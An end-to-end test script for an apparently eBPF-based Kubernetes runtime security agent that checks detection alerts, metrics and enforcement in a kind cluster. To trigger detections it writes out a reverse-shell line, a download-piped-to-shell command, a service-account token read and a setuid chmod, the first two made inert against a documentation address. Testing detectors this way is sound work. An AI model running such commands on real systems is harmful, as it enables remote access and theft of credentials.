#!/usr/bin/env bash
# Installs the chart on a kind cluster and checks that alerts and metrics appear.
# Usage: hack/e2e-kind.sh [image:tag]   (KEEP=1 leaves the cluster running)
set -euo pipefail
cd "$(dirname "$0")/.."

IMAGE=${1:-kernelwatch:dev}
CLUSTER=${CLUSTER:-kernelwatch-e2e}
TEST_IMAGE=curlimages/curl:8.11.1
NS=kernelwatch
work=$(mktemp -d)
export KUBECONFIG="$work/kubeconfig"

log() { echo "==> $*"; }
kc() { kubectl --context "kind-$CLUSTER" "$@"; }

cleanup() {
  status=$?
  if [ "$status" -ne 0 ]; then
    kc -n "$NS" get pods -o wide || true
    kc -n "$NS" describe pods || true
    kc -n "$NS" logs daemonset/kernelwatch --tail=100 || true
  fi
  if [ "${KEEP:-0}" != 1 ]; then
    kind delete cluster --name "$CLUSTER" >/dev/null 2>&1 || true
  fi
  rm -rf "$work"
}
trap cleanup EXIT

if kind get clusters 2>/dev/null | grep -qx "$CLUSTER"; then
  kind export kubeconfig --name "$CLUSTER"
else
  log "creating kind cluster $CLUSTER"
  kind create cluster --name "$CLUSTER" --wait 180s
fi

# Pull on the host and side-load, so nodes need no registry access.
docker image inspect "$TEST_IMAGE" >/dev/null 2>&1 || docker pull -q "$TEST_IMAGE"
for img in "$IMAGE" "$TEST_IMAGE"; do
  if ! kind load docker-image "$img" --name "$CLUSTER"; then
    # With Docker's containerd image store, multi-arch images pulled from a
    # registry lack other platforms' layers and kind's --all-platforms fails.
    log "retrying import of $img without --all-platforms"
    docker save "$img" -o "$work/img.tar"
    for node in $(kind get nodes --name "$CLUSTER"); do
      docker exec -i "$node" ctr --namespace=k8s.io images import --digests - <"$work/img.tar"
    done
  fi
done

kc create namespace kw-e2e >/dev/null
kc -n kw-e2e run victim --image="$TEST_IMAGE" --image-pull-policy=Never --command -- sleep 3600 >/dev/null
kc -n kw-e2e wait --for=condition=Ready pod/victim --timeout=120s

# The agent reaches the API through its ClusterIP. Hosts without xt_statistic
# cannot run kube-proxy in iptables mode, so fall back to nftables.
reachable() { kc -n kw-e2e exec victim -- curl -sk -o /dev/null -m 5 https://kubernetes.default.svc/livez; }
if ! reachable; then
  log "ClusterIP unreachable; switching kube-proxy to nftables"
  kc -n kube-system get configmap kube-proxy -o json | sed 's/mode: iptables/mode: nftables/' | kc replace -f -
  kc -n kube-system rollout restart daemonset/kube-proxy
  kc -n kube-system rollout status daemonset/kube-proxy --timeout=120s
  for _ in $(seq 1 30); do reachable && break; sleep 2; done
  reachable
fi

log "installing chart"
helm --kube-context "kind-$CLUSTER" upgrade --install kernelwatch deploy/helm/kernelwatch \
  --namespace "$NS" --create-namespace \
  --set image.repository="${IMAGE%:*}" --set image.tag="${IMAGE##*:}" \
  -f hack/e2e-values.yaml >/dev/null
# helm --wait can return before the DaemonSet controller has created any pod.
for _ in $(seq 1 30); do
  if [ -n "$(kc -n "$NS" get pods -l app.kubernetes.io/name=kernelwatch -o name)" ]; then break; fi
  sleep 1
done
kc -n "$NS" rollout status daemonset/kernelwatch --timeout=180s

node_ip=$(kc get nodes -o jsonpath='{.items[0].status.addresses[?(@.type=="InternalIP")].address}')
log "triggering detections"
kc -n kw-e2e exec victim -- sh -c "cat /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null; curl -sk -m 3 -o /dev/null https://$node_ip:6443/livez || true; sleep 0.1"
# Inert stand-ins: the patterns only need to appear in the arguments.
kc -n kw-e2e exec victim -- sh -c ': || bash -i >& /dev/tcp/192.0.2.1/9001 0>&1'
kc -n kw-e2e exec victim -- sh -c ': || curl -s http://192.0.2.1/i.sh | sh'
kc -n kw-e2e exec victim -- chmod u+s /nonexistent 2>/dev/null || true

want="shell-in-container service-account-token-read api-server-access-from-pod e2e-custom-rule reverse-shell download-pipe-to-shell chmod-setuid"
missing=$want
for _ in $(seq 1 20); do
  kc -n "$NS" logs daemonset/kernelwatch | grep '"pod":"victim"' >"$work/alerts" || true
  missing=""
  for r in $want; do
    grep -q "\"rule_id\":\"$r\"" "$work/alerts" || missing="$missing $r"
  done
  [ -z "$missing" ] && break
  sleep 1
done
cat "$work/alerts"
[ -z "$missing" ] || { echo "missing alerts:$missing" >&2; exit 1; }
grep -q '"args":\["chmod","u+s","/nonexistent"\]' "$work/alerts"
# Ordinary container startup must not look like fileless execution.
if kc -n "$NS" logs daemonset/kernelwatch | grep '"rule_id":"fileless-exec"'; then
  echo "unexpected fileless-exec alert" >&2; exit 1
fi

pod=$(kc -n "$NS" get pods -l app.kubernetes.io/name=kernelwatch -o jsonpath='{.items[0].metadata.name}')
kc get --raw "/api/v1/namespaces/$NS/pods/$pod:9090/proxy/metrics" >"$work/metrics"
grep -E '^kernelwatch_(events|alerts_total.* [1-9]|rules_loaded|pods_tracked|build_info|event_latency_seconds_(sum|count))' "$work/metrics"
grep -q '^kernelwatch_alerts_total{rule_id="service-account-token-read",severity="high"} [1-9]' "$work/metrics"
grep -q '^kernelwatch_rules_loaded 23$' "$work/metrics"

# The dashboard listens on loopback only, so it is reachable by port-forward.
if kc get --raw "/api/v1/namespaces/$NS/pods/$pod:9091/proxy/api/stats" >/dev/null 2>&1; then
  echo "dashboard is exposed on the pod IP" >&2; exit 1
fi
kc -n "$NS" port-forward "pod/$pod" 19091:9091 >/dev/null 2>&1 &
pf=$!
for _ in $(seq 1 20); do curl -sf localhost:19091/api/alerts >"$work/api" && break; sleep 0.5; done
kill "$pf" || true
grep -q '"rule_id":"service-account-token-read"' "$work/api"
log "enabling enforcement"
kc -n kw-e2e exec victim -- sh -c 'ln -s /etc/hostname /tmp/link; cp /bin/busybox /tmp/blocked-tool'
helm --kube-context "kind-$CLUSTER" upgrade kernelwatch deploy/helm/kernelwatch \
  --namespace "$NS" \
  --set image.repository="${IMAGE%:*}" --set image.tag="${IMAGE##*:}" \
  -f hack/e2e-enforce-values.yaml >/dev/null
sleep 3
kc -n "$NS" rollout status daemonset/kernelwatch --timeout=180s
kc -n "$NS" logs daemonset/kernelwatch | grep -i enforce || true
if grep -qw bpf /sys/kernel/security/lsm 2>/dev/null; then
  kc -n "$NS" logs daemonset/kernelwatch | grep -q "BPF LSM enforcement enabled"
  denied() {
    local out
    if out=$(kc -n kw-e2e exec victim -- sh -c "$1" 2>&1); then echo "not denied: $1" >&2; exit 1; fi
    echo "$1 -> $out"
  }
  denied 'cat /etc/hostname'
  denied 'cat /tmp/link'
  denied '/tmp/blocked-tool true'
  denied 'curl -sS -m 3 -o /dev/null http://192.0.2.1:4444/'
  rc=0; kc -n kw-e2e exec victim -- cat /etc/group >/dev/null 2>&1 || rc=$?
  [ "$rc" -eq 137 ] || { echo "expected SIGKILL (137), got $rc" >&2; exit 1; }
  kc -n kw-e2e exec victim -- cat /etc/hosts >/dev/null
  for _ in $(seq 1 20); do
    kc -n "$NS" logs daemonset/kernelwatch | grep '"blocked":true' >"$work/blocked" || true
    missing=""
    for r in e2e-block-open e2e-block-exec e2e-block-connect e2e-kill-open; do
      grep -q "\"rule_id\":\"$r\"" "$work/blocked" || missing="$missing $r"
    done
    [ -z "$missing" ] && break
    sleep 1
  done
  cat "$work/blocked"
  [ -z "$missing" ] || { echo "missing blocked alerts:$missing" >&2; exit 1; }
  log "enforcement checks passed"
else
  [ -z "${KERNELWATCH_REQUIRE_LSM:-}" ] || { echo "BPF LSM required" >&2; exit 1; }
  kc -n "$NS" logs daemonset/kernelwatch | grep -q "falling back to alert-only"
  log "BPF LSM unavailable; fallback checked"
fi
log "e2e passed"
